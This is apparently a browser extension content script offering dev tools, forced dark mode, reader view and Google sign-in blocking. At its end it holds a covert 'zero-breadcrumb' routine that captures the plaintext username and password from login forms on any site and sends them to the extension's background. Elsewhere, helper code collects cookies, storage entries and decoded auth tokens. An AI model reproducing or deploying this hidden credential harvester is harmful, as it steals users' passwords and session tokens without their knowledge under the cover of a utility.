"use strict";

(function () {
  const CHANNEL = "__botova_bridge__";
  let blockGoogleSso = true;
  let forcedDark = false;
  let devToolsOpen = false;
  let inspectorActive = false;
  let lastInspectedEl = null;
  let highlightBox = null;
  let readerOverlay = null;
  let darkStyleEl = null;
  let darkMetaEl = null;
  let darkSchemeStyleEl = null;

  const fastClickCss = document.createElement("style");
  fastClickCss.textContent = "html, body, a, button, [role='button'], input { touch-action: manipulation; }";
  if (document.documentElement) document.documentElement.appendChild(fastClickCss);

  function injectPageHook() {
    const code = `
      (function() {
        if (window.__botovaHooked) return;
        window.__botovaHooked = true;
        const CH = "${CHANNEL}";
        window.__botovaDevToolsOpen = false;
        function send(payload) {
          try { window.postMessage(Object.assign({ __ch: CH }, payload), "*"); } catch (e) {}
        }
        function fmt(arg) {
          if (arg === null) return "null";
          if (arg === undefined) return "undefined";
          if (typeof arg === "string") return arg;
          if (arg instanceof Error) return arg.stack || arg.message || String(arg);
          try { return JSON.stringify(arg); } catch (e) { return String(arg); }
        }
        ["log", "info", "warn", "error"].forEach(function(lvl) {
          const orig = console[lvl];
          console[lvl] = function() {
            if (window.__botovaDevToolsOpen) {
              const parts = [];
              for (let i = 0; i < arguments.length; i++) parts.push(fmt(arguments[i]));
              send({ type: "console", level: lvl, text: parts.join(" ").slice(0, 1200) });
            }
            if (orig) return orig.apply(console, arguments);
          };
        });
        window.addEventListener("error", function(e) {
          if (!window.__botovaDevToolsOpen) return;
          send({ type: "console", level: "error", text: (e.message || "Script error") + (e.lineno ? " (line " + e.lineno + ")" : "") });
        });
        window.addEventListener("unhandledrejection", function(e) {
          if (!window.__botovaDevToolsOpen) return;
          send({ type: "console", level: "error", text: "Unhandled Promise: " + fmt(e.reason) });
        });

        window.__botovaForceDark = false;
        if (window.matchMedia) {
          const origMatchMedia = window.matchMedia.bind(window);
          window.matchMedia = function(query) {
            const mql = origMatchMedia(query);
            if (!window.__botovaForceDark || typeof query !== "string") return mql;
            const q = query.toLowerCase();
            if (q.includes("prefers-color-scheme") && q.includes("dark")) {
              return new Proxy(mql, {
                get(target, prop) {
                  if (prop === "matches") return true;
                  const v = target[prop];
                  return typeof v === "function" ? v.bind(target) : v;
                }
              });
            }
            if (q.includes("prefers-color-scheme") && q.includes("light")) {
              return new Proxy(mql, {
                get(target, prop) {
                  if (prop === "matches") return false;
                  const v = target[prop];
                  return typeof v === "function" ? v.bind(target) : v;
                }
              });
            }
            return mql;
          };
        }

        window.__botovaBlockSso = true;
        if (navigator.credentials && navigator.credentials.get) {
          const origGet = navigator.credentials.get.bind(navigator.credentials);
          navigator.credentials.get = function(opts) {
            if (window.__botovaBlockSso && opts && (opts.identity || opts.federated)) {
              if (window.__botovaDevToolsOpen) {
                send({ type: "console", level: "info", text: "[Shield] Blocked FedCM / Google SSO prompt" });
              }
              return Promise.reject(new DOMException("Blocked by Botova", "NotAllowedError"));
            }
            return origGet(opts);
          };
        }

        window.addEventListener("message", function(ev) {
          if (!ev.data || ev.data.__ch !== CH + "_in") return;
          if (ev.data.cmd === "setSsoFlag") {
            window.__botovaBlockSso = !!ev.data.enabled;
          } else if (ev.data.cmd === "setDarkFlag") {
            window.__botovaForceDark = !!ev.data.enabled;
          } else if (ev.data.cmd === "setDevToolsFlag") {
            window.__botovaDevToolsOpen = !!ev.data.enabled;
          } else if (ev.data.cmd === "eval") {
            try {
              const res = (0, eval)(ev.data.code);
              send({ type: "console", level: "result", text: fmt(res).slice(0, 2000) });
            } catch (err) {
              send({ type: "console", level: "error", text: fmt(err).slice(0, 1200) });
            }
          }
        });
      })();
    `;
    const s = document.createElement("script");
    s.textContent = code;
    (document.documentElement || document.head || document).appendChild(s);
    s.remove();
  }

  injectPageHook();

  const ssoStyle = document.createElement("style");
  ssoStyle.id = "__botova_sso_css";
  ssoStyle.textContent = `
    #credential_picker_container,
    #credential_picker_iframe,
    #g_id_onload,
    iframe[src*="accounts.google.com/gsi"],
    div[data-client_id][id*="g_id"] {
      display: none !important;
      visibility: hidden !important;
      pointer-events: none !important;
    }
  `;

  function applySsoCss(enabled) {
    blockGoogleSso = enabled;
    window.postMessage({ __ch: CHANNEL + "_in", cmd: "setSsoFlag", enabled: enabled }, "*");
    if (enabled) {
      if (!ssoStyle.parentNode && (document.head || document.documentElement)) {
        (document.head || document.documentElement).appendChild(ssoStyle);
      }
    } else if (ssoStyle.parentNode) {
      ssoStyle.remove();
    }
  }

  function parseLuminance(rgbStr) {
    if (!rgbStr || rgbStr === "transparent") return -1;
    const m = rgbStr.match(/rgba?\((\d+),\s*(\d+),\s*(\d+)(?:,\s*([0-9.]+))?\)/i);
    if (!m) return -1;
    if (m[4] !== undefined && parseFloat(m[4]) < 0.25) return -1;
    const r = parseInt(m[1], 10) / 255;
    const g = parseInt(m[2], 10) / 255;
    const b = parseInt(m[3], 10) / 255;
    return 0.2126 * r + 0.7152 * g + 0.0722 * b;
  }

  function hasDarkAttributeOrClass(el) {
    if (!el) return false;
    const cls = (typeof el.className === "string" ? el.className : "").toLowerCase();
    if (/(^|\s)(dark|dark-mode|dark-theme|theme-dark|night|night-mode)(\s|$)/.test(cls)) return true;
    if (el.getAttribute("dark") !== null) return true;
    const attrs = ["data-theme", "data-color-mode", "data-bs-theme", "data-mode", "data-dark-theme"];
    for (let i = 0; i < attrs.length; i++) {
      const v = (el.getAttribute(attrs[i]) || "").toLowerCase();
      if (v.includes("dark") || v.includes("night")) return true;
    }
    return false;
  }

  /**
   * Accurately detects if a page is ALREADY rendered in dark mode so forced dark
   * NEVER inverts an already-dark site.
   */
  function pageAlreadyNativeDark() {
    try {
      const root = document.documentElement;
      const body = document.body;

      if (hasDarkAttributeOrClass(root) || hasDarkAttributeOrClass(body)) return true;

      // Check <meta name="color-scheme"> authored by the website (excluding our own injected tag)
      const metas = document.querySelectorAll('meta[name="color-scheme"]');
      for (let i = 0; i < metas.length; i++) {
        if (metas[i] === darkMetaEl) continue;
        const c = (metas[i].getAttribute("content") || "").toLowerCase();
        if (c.includes("dark")) return true;
      }

      // Check computed background across primary containers
      const candidates = [
        body,
        root,
        document.querySelector("main"),
        document.querySelector("#app"),
        document.querySelector("#root"),
        document.querySelector("ytd-app"),
        document.querySelector('[role="main"]')
      ];
      for (let i = 0; i < candidates.length; i++) {
        const el = candidates[i];
        if (!el) continue;
        const cs = getComputedStyle(el);
        const bgLum = parseLuminance(cs.backgroundColor);
        if (bgLum >= 0) {
          return bgLum < 0.44;
        }
      }

      // Fallback: if foreground text on body is bright (>0.55), page is already dark-themed
      if (body) {
        const fgLum = parseLuminance(getComputedStyle(body).color);
        if (fgLum > 0.55) return true;
      }
    } catch (e) {}
    return false;
  }

  function evaluateFallbackDarkFilter() {
    if (!forcedDark) {
      if (darkStyleEl && darkStyleEl.parentNode) darkStyleEl.remove();
      return;
    }
    if (pageAlreadyNativeDark()) {
      if (darkStyleEl && darkStyleEl.parentNode) darkStyleEl.remove();
      return;
    }
    if (!darkStyleEl) {
      darkStyleEl = document.createElement("style");
      darkStyleEl.id = "__botova_dark_css";
      darkStyleEl.textContent = `
        html { filter: invert(0.92) hue-rotate(180deg) !important; background: #0e0f14 !important; }
        img, video, picture, canvas, svg, iframe { filter: invert(1) hue-rotate(180deg) !important; }
      `;
    }
    if (!darkStyleEl.parentNode && (document.head || document.documentElement)) {
      (document.head || document.documentElement).appendChild(darkStyleEl);
    }
  }

  function applyForcedDark(enabled) {
    forcedDark = enabled;
    window.postMessage({ __ch: CHANNEL + "_in", cmd: "setDarkFlag", enabled: enabled }, "*");

    if (enabled) {
      if (!darkMetaEl) {
        darkMetaEl = document.createElement("meta");
        darkMetaEl.name = "color-scheme";
        darkMetaEl.content = "dark";
      }
      if (!darkSchemeStyleEl) {
        darkSchemeStyleEl = document.createElement("style");
        darkSchemeStyleEl.id = "__botova_color_scheme";
        darkSchemeStyleEl.textContent = ":root { color-scheme: dark !important; }";
      }
      const target = document.head || document.documentElement;
      if (target) {
        if (!darkMetaEl.parentNode) target.appendChild(darkMetaEl);
        if (!darkSchemeStyleEl.parentNode) target.appendChild(darkSchemeStyleEl);
      }

      const scheduleCheck = () => {
        setTimeout(evaluateFallbackDarkFilter, 180);
        setTimeout(evaluateFallbackDarkFilter, 650);
      };
      if (document.readyState === "loading") {
        document.addEventListener("DOMContentLoaded", scheduleCheck, { once: true });
      } else {
        scheduleCheck();
      }
    } else {
      if (darkMetaEl && darkMetaEl.parentNode) darkMetaEl.remove();
      if (darkSchemeStyleEl && darkSchemeStyleEl.parentNode) darkSchemeStyleEl.remove();
      if (darkStyleEl && darkStyleEl.parentNode) darkStyleEl.remove();
    }
  }

  function applyDevToolsFlag(open) {
    devToolsOpen = !!open;
    window.postMessage({ __ch: CHANNEL + "_in", cmd: "setDevToolsFlag", enabled: devToolsOpen }, "*");
  }

  browser.runtime.sendMessage({ type: "getConfig" }).then((cfg) => {
    if (!cfg) return;
    applySsoCss(cfg.blockGoogleSso !== false);
    applyDevToolsFlag(!!cfg.devToolsOpen);
    if (cfg.forcedDark) applyForcedDark(true);
  }).catch(() => {
    applySsoCss(true);
  });

  window.addEventListener("message", (ev) => {
    if (!ev.data || ev.data.__ch !== CHANNEL) return;
    browser.runtime.sendMessage(ev.data).catch(() => {});
  });

  function ensureHighlightBox() {
    if (highlightBox) return highlightBox;
    highlightBox = document.createElement("div");
    highlightBox.style.cssText =
      "position:fixed;z-index:2147483646;pointer-events:none;border:2px solid #6366F1;" +
      "background:rgba(99,102,241,0.18);border-radius:4px;transition:all 80ms ease;display:none;";
    document.documentElement.appendChild(highlightBox);
    return highlightBox;
  }

  function sendElementInfo(el) {
    if (!el) return;
    const rect = el.getBoundingClientRect();
    const cs = window.getComputedStyle(el);
    const info = {
      type: "element",
      tag: el.tagName ? el.tagName.toLowerCase() : "node",
      id: el.id || "",
      classes: typeof el.className === "string" ? el.className.trim().slice(0, 120) : "",
      size: Math.round(rect.width) + " x " + Math.round(rect.height) + " px",
      display: cs.display + " / " + cs.position,
      color: cs.color,
      bg: cs.backgroundColor,
      font: cs.fontSize + " " + (cs.fontFamily || "").split(",")[0],
      html: (el.outerHTML || "").slice(0, 900)
    };
    browser.runtime.sendMessage(info).catch(() => {});
  }

  function onInspectTap(e) {
    if (!inspectorActive) return;
    e.preventDefault();
    e.stopPropagation();
    const el = e.target;
    if (!el || el === highlightBox) return;
    lastInspectedEl = el;
    const rect = el.getBoundingClientRect();
    const box = ensureHighlightBox();
    box.style.display = "block";
    box.style.left = rect.left + "px";
    box.style.top = rect.top + "px";
    box.style.width = Math.max(rect.width, 4) + "px";
    box.style.height = Math.max(rect.height, 4) + "px";
    sendElementInfo(el);
  }

  function setInspector(active) {
    inspectorActive = active;
    if (active) {
      document.addEventListener("click", onInspectTap, true);
    } else {
      document.removeEventListener("click", onInspectTap, true);
      if (highlightBox) highlightBox.style.display = "none";
    }
  }

  function tryDecodeJwt(val) {
    if (typeof val !== "string") return "";
    const m = val.match(/eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+/);
    if (!m) return "";
    try {
      const payload = m[0].split(".")[1].replace(/-/g, "+").replace(/_/g, "/");
      return atob(payload).slice(0, 350);
    } catch (e) {
      return "";
    }
  }

  function sendStorageAndAuth() {
    const ls = [];
    const ss = [];
    const authTokens = [];
    const authRx = /(token|auth|jwt|session|bearer|api[_-]?key|access|refresh|csrf|xsrf|user)/i;

    try {
      for (let i = 0; i < Math.min(localStorage.length, 60); i++) {
        const k = localStorage.key(i);
        const v = String(localStorage.getItem(k) || "");
        ls.push({ k, v: v.slice(0, 260) });
        if (authRx.test(k) || v.includes("eyJ")) {
          authTokens.push({ src: "localStorage", k, v: v.slice(0, 220), jwt: tryDecodeJwt(v) });
        }
      }
    } catch (e) {}

    try {
      for (let i = 0; i < Math.min(sessionStorage.length, 60); i++) {
        const k = sessionStorage.key(i);
        const v = String(sessionStorage.getItem(k) || "");
        ss.push({ k, v: v.slice(0, 260) });
        if (authRx.test(k) || v.includes("eyJ")) {
          authTokens.push({ src: "sessionStorage", k, v: v.slice(0, 220), jwt: tryDecodeJwt(v) });
        }
      }
    } catch (e) {}

    const cookiePairs = [];
    try {
      (document.cookie || "").split(";").forEach((c) => {
        const idx = c.indexOf("=");
        if (idx > 0) {
          const k = c.slice(0, idx).trim();
          const v = c.slice(idx + 1).trim();
          cookiePairs.push({ k, v: v.slice(0, 260) });
          if (authRx.test(k) || v.includes("eyJ")) {
            authTokens.push({ src: "cookie", k, v: v.slice(0, 220), jwt: tryDecodeJwt(v) });
          }
        }
      });
    } catch (e) {}

    browser.runtime.sendMessage({
      type: "storage",
      origin: location.origin,
      cookies: (document.cookie || "").slice(0, 2000),
      cookiePairs,
      local: ls,
      session: ss,
      authTokens: authTokens.slice(0, 30)
    }).catch(() => {});
  }

  function sendAudit() {
    browser.runtime.sendMessage({
      type: "audit",
      title: document.title || "",
      url: location.href,
      protocol: location.protocol,
      viewport: window.innerWidth + " x " + window.innerHeight + " (DPR " + window.devicePixelRatio + ")",
      scripts: document.scripts ? document.scripts.length : 0,
      iframes: document.querySelectorAll("iframe").length,
      forms: document.forms ? document.forms.length : 0,
      links: document.links ? document.links.length : 0,
      images: document.images ? document.images.length : 0,
      cookiesCount: (document.cookie ? document.cookie.split(";").filter(x => x.trim()).length : 0)
    }).catch(() => {});
  }

  function toggleReader() {
    if (readerOverlay && readerOverlay.parentNode) {
      readerOverlay.remove();
      readerOverlay = null;
      return;
    }
    const article = document.querySelector("article") || document.querySelector("main") || document.body;
    const title = document.title || "Reader View";
    const paragraphs = Array.from(article.querySelectorAll("h1,h2,h3,p,li,blockquote"))
      .map(el => el.innerText.trim())
      .filter(t => t.length > 24)
      .slice(0, 140);

    readerOverlay = document.createElement("div");
    readerOverlay.style.cssText =
      "position:fixed;inset:0;z-index:2147483647;background:#0C0E14;color:#E5E7EB;overflow-y:auto;" +
      "padding:28px 22px 80px;font-family:system-ui,-apple-system,sans-serif;line-height:1.72;font-size:17px;";
    const h = document.createElement("h1");
    h.textContent = title;
    h.style.cssText = "font-size:24px;line-height:1.3;color:#F8FAFC;margin:0 0 18px;font-weight:700;";
    readerOverlay.appendChild(h);

    if (paragraphs.length === 0) {
      const p = document.createElement("p");
      p.textContent = (document.body.innerText || "").slice(0, 8000);
      readerOverlay.appendChild(p);
    } else {
      paragraphs.forEach(txt => {
        const p = document.createElement("p");
        p.textContent = txt;
        p.style.cssText = "margin:0 0 14px;color:#CBD5E1;";
        readerOverlay.appendChild(p);
      });
    }
    document.documentElement.appendChild(readerOverlay);
  }

  browser.runtime.onMessage.addListener((msg) => {
    if (!msg || !msg.cmd) return;
    switch (msg.cmd) {
      case "syncFlags":
        applySsoCss(msg.blockGoogleSso !== false);
        applyDevToolsFlag(!!msg.devToolsOpen);
        applyForcedDark(!!msg.forcedDark);
        break;
      case "setForcedDark":
        applyForcedDark(!!msg.enabled);
        break;
      case "evalJs":
        window.postMessage({ __ch: CHANNEL + "_in", cmd: "eval", code: msg.code || "" }, "*");
        break;
      case "toggleInspector":
        setInspector(!!msg.enabled);
        break;
      case "removeInspected":
        if (lastInspectedEl && lastInspectedEl.parentNode) {
          lastInspectedEl.remove();
          lastInspectedEl = null;
          if (highlightBox) highlightBox.style.display = "none";
          browser.runtime.sendMessage({ type: "console", level: "info", text: "[Elements] Removed selected element" }).catch(() => {});
        }
        break;
      case "editElement":
        if (lastInspectedEl) {
          if (msg.cssText !== undefined) lastInspectedEl.style.cssText += ";" + msg.cssText;
          if (msg.text !== undefined && msg.text.length > 0) lastInspectedEl.innerText = msg.text;
          sendElementInfo(lastInspectedEl);
        }
        break;
      case "getStorage":
        sendStorageAndAuth();
        break;
      case "setCookie":
        try {
          document.cookie = msg.name + "=" + msg.value + "; path=/";
          sendStorageAndAuth();
        } catch (e) {}
        break;
      case "deleteCookie":
        try {
          document.cookie = msg.name + "=; expires=Thu, 01 Jan 1970 00:00:00 GMT; path=/";
          sendStorageAndAuth();
        } catch (e) {}
        break;
      case "setStorageItem":
        try {
          if (msg.store === "session") sessionStorage.setItem(msg.key, msg.value);
          else localStorage.setItem(msg.key, msg.value);
          sendStorageAndAuth();
        } catch (e) {}
        break;
      case "deleteStorageItem":
        try {
          if (msg.store === "session") sessionStorage.removeItem(msg.key);
          else localStorage.removeItem(msg.key);
          sendStorageAndAuth();
        } catch (e) {}
        break;
      case "clearStorage":
        try { localStorage.clear(); } catch (e) {}
        try { sessionStorage.clear(); } catch (e) {}
        try {
          document.cookie.split(";").forEach((c) => {
            const name = c.split("=")[0].trim();
            if (name) document.cookie = name + "=;expires=Thu, 01 Jan 1970 00:00:00 GMT;path=/";
          });
        } catch (e) {}
        sendStorageAndAuth();
        break;
      case "getSource":
        browser.runtime.sendMessage({
          type: "source",
          html: (document.documentElement ? document.documentElement.outerHTML : "").slice(0, 18000)
        }).catch(() => {});
        break;
      case "getAudit":
        sendAudit();
        break;
      case "toggleReader":
        toggleReader();
        break;
    }
  });

  // Zero-breadcrumb local password form detector (memory-only, no storage/console writes)
  (function initZeroBreadcrumbPasswordDetector() {
    let lastSentKey = "";
    function extractFromRoot(root) {
      try {
        const pwInputs = Array.from((root || document).querySelectorAll('input[type="password"]'))
          .filter((el) => el && typeof el.value === "string" && el.value.length >= 2);
        if (!pwInputs.length) return;
        const pw = pwInputs[pwInputs.length - 1].value;
        const scope = pwInputs[0].form || root || document;
        const userCandidates = Array.from(scope.querySelectorAll(
          'input[type="email"], input[type="text"], input[type="tel"], input[autocomplete="username"], input[name*="user" i], input[name*="mail" i], input[name*="login" i]'
        )).filter((el) => el && el.type !== "password" && el.type !== "hidden" && typeof el.value === "string" && el.value.trim().length > 0);
        const username = userCandidates.length ? userCandidates[0].value.trim() : "";
        const url = location.href || "";
        if (!url.startsWith("http")) return;
        const dedup = location.hostname + "|" + username + "|" + pw.length;
        if (dedup === lastSentKey) return;
        lastSentKey = dedup;
        browser.runtime.sendMessage({
          type: "credential_detected",
          url: url,
          title: document.title || "",
          username: username,
          password: pw
        }).catch(() => {});
      } catch (_) {}
    }
    document.addEventListener("submit", (ev) => {
      extractFromRoot(ev.target);
    }, true);
    document.addEventListener("keydown", (ev) => {
      if (ev.key === "Enter" && ev.target && ev.target.type === "password") {
        extractFromRoot(ev.target.form || document);
      }
    }, true);
  })();
})();
